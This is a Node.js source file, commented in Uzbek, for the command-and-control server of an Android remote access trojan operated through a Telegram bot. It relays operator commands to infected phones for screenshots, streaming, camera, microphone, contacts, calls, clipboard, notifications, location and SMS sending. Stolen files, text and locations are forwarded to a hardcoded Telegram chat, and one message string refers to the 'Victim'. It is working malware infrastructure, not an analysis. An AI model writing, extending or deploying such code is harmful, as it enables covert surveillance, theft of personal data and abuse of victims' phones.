const express = require('express');
const WebSocket = require('ws');
const http = require('http');
const TelegramBot = require('node-telegram-bot-api');
const { v4: uuidv4 } = require('uuid');
const multer = require('multer');
const bodyParser = require('body-parser');

const BOT_TOKEN =
 process.env.BOT_TOKEN ||
 '8927486952:AAGx35hAOIlsPc5KwuJtVQHFcHl_8cGDuiE';

const TELEGRAM_CHAT_ID = String(
 process.env.TELEGRAM_CHAT_ID || '6249830644'
);

const PORT = Number(process.env.PORT || 8080);

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });
const bot = new TelegramBot(BOT_TOKEN, { polling: true });

const upload = multer({
 storage: multer.memoryStorage(),
 limits: {
 fileSize: 50 * 1024 * 1024
 }
});

app.use(bodyParser.json({ limit: '10mb' }));

// UUID -> qurilma ma'lumotlari
const clients = new Map();

// Telegram chat ID -> tanlangan qurilma UUID
const selectedDevices = new Map();

// SMS yuborish jarayonlari
const smsFlows = new Map();

// Bu buyruqlar serverning o‘zi tomonidan bajariladi.
// Ro‘yxatda bo‘lmagan barcha /buyruqlar telefonga yuboriladi.
const LOCAL_COMMANDS = new Set([
 '/start',
 '/help',
 '/commands',
 '/devices',
 '/use',
 '/cmd',
 '/screenshot',
 '/stream',
 '/flash_on',
 '/flash_off'
]);

function escapeHtml(value) {
 return String(value ?? '')
.replaceAll('&', '&amp;')
.replaceAll('<', '&lt;')
.replaceAll('>', '&gt;');
}

function isAuthorizedChat(chatId) {
 return String(chatId) === TELEGRAM_CHAT_ID;
}

function getOnlineDevices() {
 return [...wss.clients].filter(
 (client) =>
 client.readyState === WebSocket.OPEN &&
 typeof client.uuid === 'string'
 );
}

function getDeviceByUuid(deviceUuid) {
 if (!deviceUuid) {
 return null;
 }

 return (
 getOnlineDevices().find(
 (client) => client.uuid === deviceUuid
 ) || null
 );
}

function resolveTargetDevice(chatId, explicitUuid = '') {
 if (explicitUuid) {
 return getDeviceByUuid(explicitUuid.trim());
 }

 const normalizedChatId = String(chatId);
 const selectedUuid = selectedDevices.get(normalizedChatId);
 const selectedDevice = getDeviceByUuid(selectedUuid);

 if (selectedDevice) {
 return selectedDevice;
 }

 if (selectedUuid) {
 selectedDevices.delete(normalizedChatId);
 }

 const onlineDevices = getOnlineDevices();

 if (onlineDevices.length === 1) {
 return onlineDevices[0];
 }

 return null;
}

function sendNoTargetMessage(chatId, explicitUuid = '') {
 if (explicitUuid) {
 return bot.sendMessage(
 chatId,
 '❌ Bu UUID ga ega ulangan qurilma topilmadi. /devices bilan tekshiring.'
 );
 }

 const onlineCount = getOnlineDevices().length;

 if (onlineCount === 0) {
 return bot.sendMessage(
 chatId,
 '❌ Hozircha hech qanday telefon ulanmagan.'
 );
 }

 return bot.sendMessage(
 chatId,
 '⚠️ Bir nechta telefon ulangan.\n\n' +
 '/devices orqali UUID ni oling va /use UUID bilan telefonni tanlang.'
 );
}

function forwardRawCommand(
 chatId,
 command,
 explicitUuid = '',
 commandName = 'Buyruq'
) {
 if (!isAuthorizedChat(chatId)) {
 return;
 }

 const cleanCommand = String(command || '').trim();

 if (!cleanCommand) {
 bot.sendMessage(chatId, '❌ Yuboriladigan buyruq bo‘sh.');
 return;
 }

 const target = resolveTargetDevice(chatId, explicitUuid);

 if (!target) {
 sendNoTargetMessage(chatId, explicitUuid);
 return;
 }

 try {
 target.send(cleanCommand, (error) => {
 if (error) {
 bot.sendMessage(
 chatId,
 `❌ ${commandName} yuborilmadi: ${escapeHtml(error.message)}`
 );
 return;
 }

 const metadata = clients.get(target.uuid);

 bot.sendMessage(
 chatId,
 `✅ <b>${escapeHtml(commandName)}</b> telefonga yuborildi.\n\n` +
 `📱 Qurilma: <b>${escapeHtml(
 metadata?.model || 'Noma’lum'
 )}</b>\n` +
 `🆔 UUID: <code>${target.uuid}</code>\n` +
 `📤 Buyruq: <code>${escapeHtml(cleanCommand)}</code>\n\n` +
 'Telefon bajargach, natija shu yerga qaytadi.',
 { parse_mode: 'HTML' }
 );
 });
 } catch (error) {
 bot.sendMessage(
 chatId,
 `❌ Buyruq yuborishda xatolik: ${escapeHtml(error.message)}`
 );
 }
}

function isImageBuffer(buffer) {
 if (!Buffer.isBuffer(buffer) || buffer.length < 4) {
 return false;
 }

 const isPng =
 buffer[0] === 0x89 &&
 buffer[1] === 0x50 &&
 buffer[2] === 0x4e &&
 buffer[3] === 0x47;

 const isJpeg =
 buffer[0] === 0xff &&
 buffer[1] === 0xd8 &&
 buffer[2] === 0xff;

 return isPng || isJpeg;
}

function getCommandName(text) {
 const firstPart = String(text || '')
.trim()
.split(/\s+/)[0]
.toLowerCase();

 return firstPart.split('@')[0];
}

app.get('/', (req, res) => {
 res.status(200).send(
 '<h1 align="center">Server muvaffaqiyatli ishga tushdi</h1>'
 );
});

app.get('/health', (req, res) => {
 res.status(200).json({
 status: 'ok',
 connectedDevices: getOnlineDevices().length
 });
});

app.post('/uploadFile', upload.single('file'), async (req, res) => {
 try {
 if (!req.file) {
 res.status(400).send('Fayl yuborilmadi.');
 return;
 }

 const model = req.headers.model || 'Noma’lum qurilma';

 await bot.sendDocument(
 TELEGRAM_CHAT_ID,
 req.file.buffer,
 {
 caption: `📁 <b>${escapeHtml(model)}</b> qurilmasidan fayl`,
 parse_mode: 'HTML'
 },
 {
 filename: req.file.originalname || 'file.bin',
 contentType:
 req.file.mimetype || 'application/octet-stream'
 }
 );

 res.status(200).send('');
 } catch (error) {
 console.error('uploadFile xatosi:', error);
 res.status(500).send('Faylni Telegramga yuborishda xatolik.');
 }
});

app.post('/uploadText', async (req, res) => {
 try {
 const model = req.headers.model || 'Noma’lum qurilma';
 const text = req.body?.text;

 if (typeof text !== 'string' || !text.trim()) {
 res.status(400).send('Matn yuborilmadi.');
 return;
 }

 await bot.sendMessage(
 TELEGRAM_CHAT_ID,
 `📩 <b>${escapeHtml(model)}</b> qurilmasidan xabar:\n\n` +
 escapeHtml(text.slice(0, 3500)),
 { parse_mode: 'HTML' }
 );

 res.status(200).send('');
 } catch (error) {
 console.error('uploadText xatosi:', error);
 res.status(500).send('Matnni Telegramga yuborishda xatolik.');
 }
});

app.post('/uploadLocation', async (req, res) => {
 try {
 const latitude = Number(req.body?.lat);
 const longitude = Number(req.body?.lon);

 if (
 !Number.isFinite(latitude) ||
 !Number.isFinite(longitude)
 ) {
 res.status(400).send('Joylashuv koordinatalari noto‘g‘ri.');
 return;
 }

 const model = req.headers.model || 'Noma’lum qurilma';

 await bot.sendLocation(
 TELEGRAM_CHAT_ID,
 latitude,
 longitude
 );

 await bot.sendMessage(
 TELEGRAM_CHAT_ID,
 `📍 <b>${escapeHtml(model)}</b> qurilmasining joylashuvi`,
 { parse_mode: 'HTML' }
 );

 res.status(200).send('');
 } catch (error) {
 console.error('uploadLocation xatosi:', error);
 res.status(500).send('Joylashuvni Telegramga yuborishda xatolik.');
 }
});

wss.on('connection', (ws, req) => {
 const deviceUuid = uuidv4();

 const metadata = {
 model: req.headers.model || 'Noma’lum model',
 battery: req.headers.battery || 'Noma’lum',
 version: req.headers.version || 'Noma’lum',
 brightness: req.headers.brightness || 'Noma’lum',
 provider: req.headers.provider || 'Noma’lum'
 };

 ws.uuid = deviceUuid;
 ws.isAlive = true;
 clients.set(deviceUuid, metadata);

 bot.sendMessage(
 TELEGRAM_CHAT_ID,
 '✅ <b>Yangi telefon ulandi</b>\n\n' +
 `📱 Model: <b>${escapeHtml(metadata.model)}</b>\n` +
 `🔋 Batareya: <b>${escapeHtml(metadata.battery)}</b>\n` +
 `🤖 Android: <b>${escapeHtml(metadata.version)}</b>\n` +
 `📡 Operator: <b>${escapeHtml(metadata.provider)}</b>\n` +
 `🆔 UUID: <code>${deviceUuid}</code>`,
 { parse_mode: 'HTML' }
 );

 ws.on('pong', () => {
 ws.isAlive = true;
 });

 ws.on('message', async (data, isBinary) => {
 try {
 if (isBinary) {
 const buffer = Buffer.from(data);

 if (isImageBuffer(buffer)) {
 await bot.sendPhoto(TELEGRAM_CHAT_ID, buffer, {
 caption:
 `📸 ${escapeHtml(metadata.model)} qurilmasidan natija`
 });
 } else {
 await bot.sendDocument(
 TELEGRAM_CHAT_ID,
 buffer,
 {
 caption:
 `📦 ${escapeHtml(metadata.model)} qurilmasidan ma’lumot`
 },
 {
 filename: `result-${Date.now()}.bin`,
 contentType: 'application/octet-stream'
 }
 );
 }

 return;
 }

 const text = data.toString().trim();

 if (!text) {
 return;
 }

 const protocolMessages = [
 'screenshot',
 'stream',
 'stream:start',
 'flash:on',
 'flash:off',
 'ping',
 'pong'
 ];

 if (protocolMessages.includes(text)) {
 return;
 }

 await bot.sendMessage(
 TELEGRAM_CHAT_ID,
 `📥 <b>${escapeHtml(metadata.model)}</b> javobi:\n\n` +
 escapeHtml(text.slice(0, 3500)),
 { parse_mode: 'HTML' }
 );
 } catch (error) {
 console.error(
 'Telefon javobini Telegramga yuborishda xatolik:',
 error
 );
 }
 });

 ws.on('close', () => {
 clients.delete(deviceUuid);

 for (const [chatId, selectedUuid] of selectedDevices.entries()) {
 if (selectedUuid === deviceUuid) {
 selectedDevices.delete(chatId);
 }
 }

 bot.sendMessage(
 TELEGRAM_CHAT_ID,
 '❌ <b>Telefon serverdan uzildi</b>\n\n' +
 `📱 Model: <b>${escapeHtml(metadata.model)}</b>\n` +
 `🆔 UUID: <code>${deviceUuid}</code>`,
 { parse_mode: 'HTML' }
 );
 });

 ws.on('error', (error) => {
 console.error(
 `WebSocket xatosi (${deviceUuid}):`,
 error.message
 );
 });
});

const heartbeatInterval = setInterval(() => {
 for (const ws of wss.clients) {
 if (ws.isAlive === false) {
 ws.terminate();
 continue;
 }

 ws.isAlive = false;
 ws.ping();
 }
}, 30000);

wss.on('close', () => {
 clearInterval(heartbeatInterval);
});

function sendHelp(chatId) {
 bot.sendMessage(
 chatId,
 '✅ <b>Server tayyor</b>\n\n' +
 '<b>Server buyruqlari:</b>\n' +
 '/devices — ulangan telefonlar\n' +
 '/use UUID — telefonni tanlash\n' +
 '/screenshot — screenshot buyrug‘i\n' +
 '/stream — stream buyrug‘i\n' +
 '/flash_on — chiroqni yoqish\n' +
 '/flash_off — chiroqni o‘chirish\n\n' +
 '<b>Boshqa barcha funksiyalar:</b>\n' +
 'Telefon qo‘llab-quvvatlaydigan istalgan /buyruqni yuboring. ' +
 'U avtomatik ravishda tanlangan telefonga yetkaziladi.\n\n' +
 'Slash belgisisiz buyruq uchun:\n' +
 '<code>/cmd buyruq</code>\n\n' +
 '<b>Misollar:</b>\n' +
 '<code>/camera</code>\n' +
 '<code>/microphone</code>\n' +
 '<code>/contacts</code>\n' +
 '<code>/calls</code>\n' +
 '<code>/apps</code>\n' +
 '<code>/deviceinfo</code>\n' +
 '<code>/location</code>\n' +
 '<code>/clipboard</code>\n' +
 '<code>/notifications</code>\n' +
 '<code>/cmd flash:on</code>',
 { parse_mode: 'HTML' }
 );
}

bot.onText(/\/(?:start|help|commands)(?:@\w+)?$/, (message) => {
 if (isAuthorizedChat(message.chat.id)) {
 sendHelp(message.chat.id);
 }
});

bot.onText(/\/devices(?:@\w+)?$/, (message) => {
 if (!isAuthorizedChat(message.chat.id)) {
 return;
 }

 const onlineDevices = getOnlineDevices();

 if (onlineDevices.length === 0) {
 bot.sendMessage(message.chat.id, '❌ Ulangan telefonlar yo‘q.');
 return;
 }

 const selectedUuid = selectedDevices.get(
 String(message.chat.id)
 );

 const deviceList = onlineDevices.map((device, index) => {
 const metadata = clients.get(device.uuid);
 const selectedMark =
 device.uuid === selectedUuid ? ' ✅ TANLANGAN': '';

 return (
 `${index + 1}. 📱 ${escapeHtml(
 metadata?.model || 'Noma’lum'
 )}${selectedMark}\n` +
 `🔋 ${escapeHtml(metadata?.battery || 'Noma’lum')}\n` +
 `🆔 <code>${device.uuid}</code>`
 );
 });

 bot.sendMessage(
 message.chat.id,
 `📱 Ulangan telefonlar: ${onlineDevices.length}\n\n` +
 deviceList.join('\n\n'),
 { parse_mode: 'HTML' }
 );
});

bot.onText(/\/use(?:@\w+)?\s+(.+)$/, (message, match) => {
 if (!isAuthorizedChat(message.chat.id)) {
 return;
 }

 const deviceUuid = match[1].trim();
 const device = getDeviceByUuid(deviceUuid);

 if (!device) {
 bot.sendMessage(
 message.chat.id,
 '❌ Qurilma topilmadi yoki serverdan uzilgan.'
 );
 return;
 }

 selectedDevices.set(
 String(message.chat.id),
 deviceUuid
 );

 const metadata = clients.get(deviceUuid);

 bot.sendMessage(
 message.chat.id,
 `✅ <b>${escapeHtml(
 metadata?.model || 'Qurilma'
 )}</b> boshqaruv uchun tanlandi.\n\n` +
 'Endi telefon qo‘llab-quvvatlaydigan barcha buyruqlarni yuborishingiz mumkin.',
 { parse_mode: 'HTML' }
 );
});

bot.onText(
 /\/cmd(?:@\w+)?\s+([\s\S]+)$/,
 (message, match) => {
 if (!isAuthorizedChat(message.chat.id)) {
 return;
 }

 forwardRawCommand(
 message.chat.id,
 match[1],
 '',
 'Maxsus buyruq'
 );
 }
);

bot.onText(
 /\/screenshot(?:@\w+)?(?:\s+(.+))?$/,
 (message, match) => {
 forwardRawCommand(
 message.chat.id,
 'screenshot',
 match[1] || '',
 '📸 Screenshot'
 );
 }
);

bot.onText(
 /\/stream(?:@\w+)?(?:\s+(.+))?$/,
 (message, match) => {
 forwardRawCommand(
 message.chat.id,
 'stream',
 match[1] || '',
 '🎥 Stream'
 );
 }
);

bot.onText(
 /\/flash_on(?:@\w+)?(?:\s+(.+))?$/,
 (message, match) => {
 forwardRawCommand(
 message.chat.id,
 'flash:on',
 match[1] || '',
 '🔦 Flash ON'
 );
 }
);

bot.onText(
 /\/flash_off(?:@\w+)?(?:\s+(.+))?$/,
 (message, match) => {
 forwardRawCommand(
 message.chat.id,
 'flash:off',
 match[1] || '',
 '🔦 Flash OFF'
 );
 }
);

// Inline tugma bosilganda callback_data telefonga yuboriladi.
bot.on('callback_query', (query) => {
 const chatId = query.message?.chat?.id;

 if (!chatId || !isAuthorizedChat(chatId)) {
 bot.answerCallbackQuery(query.id, {
 text: 'Ruxsat yo‘q.'
 });
 return;
 }

 if (!query.data) {
 bot.answerCallbackQuery(query.id);
 return;
 }

 const target = resolveTargetDevice(chatId);

 if (!target) {
 bot.answerCallbackQuery(query.id, {
 text: 'Telefon tanlanmagan yoki ulanmagan.',
 show_alert: true
 });
 sendNoTargetMessage(chatId);
 return;
 }

 target.send(query.data, (error) => {
 if (error) {
 bot.answerCallbackQuery(query.id, {
 text: 'Buyruq yuborilmadi.',
 show_alert: true
 });
 return;
 }

 bot.answerCallbackQuery(query.id, {
 text: 'Buyruq telefonga yuborildi.'
 });
 });
});

bot.on('message', (message) => {
 if (
 !isAuthorizedChat(message.chat.id) ||
 typeof message.text !== 'string'
 ) {
 return;
 }

 const chatId = String(message.chat.id);
 const replyText = message.reply_to_message?.text || '';

 if (
 replyText.includes(
 '°• 🗯️𝐑𝐞𝐩𝐥𝐲 𝐎𝐟 𝐘𝐨𝐮𝐫 𝐕𝐢𝐜𝐭𝐢𝐦 𝐌𝐞𝐬𝐬𝐚𝐠𝐞🌨️'
 )
 ) {
 smsFlows.set(chatId, {
 number: message.text.trim()
 });

 bot.sendMessage(
 message.chat.id,
 'Endi ushbu raqamga yuboriladigan xabarni kiriting.',
 {
 reply_markup: {
 force_reply: true
 }
 }
 );

 return;
 }

 if (
 replyText.includes(
 'Endi ushbu raqamga yuboriladigan xabarni kiriting.'
 )
 ) {
 const flow = smsFlows.get(chatId);

 if (!flow) {
 bot.sendMessage(
 message.chat.id,
 '❌ SMS jarayoni topilmadi. Qaytadan urinib ko‘ring.'
 );
 return;
 }

 const target = resolveTargetDevice(chatId);

 if (!target) {
 sendNoTargetMessage(message.chat.id);
 return;
 }

 target.send(
 `send_message:${flow.number}/${message.text}`,
 (error) => {
 smsFlows.delete(chatId);

 if (error) {
 bot.sendMessage(
 message.chat.id,
 `❌ SMS buyrug‘i yuborilmadi: ${error.message}`
 );
 return;
 }

 bot.sendMessage(
 message.chat.id,
 '✅ SMS yuborish buyrug‘i telefonga yetkazildi.'
 );
 }
 );

 return;
 }

 const text = message.text.trim();

 if (!text.startsWith('/')) {
 return;
 }

 const commandName = getCommandName(text);

 if (LOCAL_COMMANDS.has(commandName)) {
 return;
 }

 // Boshqa barcha /buyruqlarni o‘zgartirmasdan telefonga yuborish.
 forwardRawCommand(
 message.chat.id,
 text,
 '',
 '📤 Telefon buyrug‘i'
 );
});

bot.on('polling_error', (error) => {
 console.error('Telegram polling xatosi:', error.message);
});

server.listen(PORT, () => {
 console.log(`Server ${PORT} portida ishga tushdi.`);
});
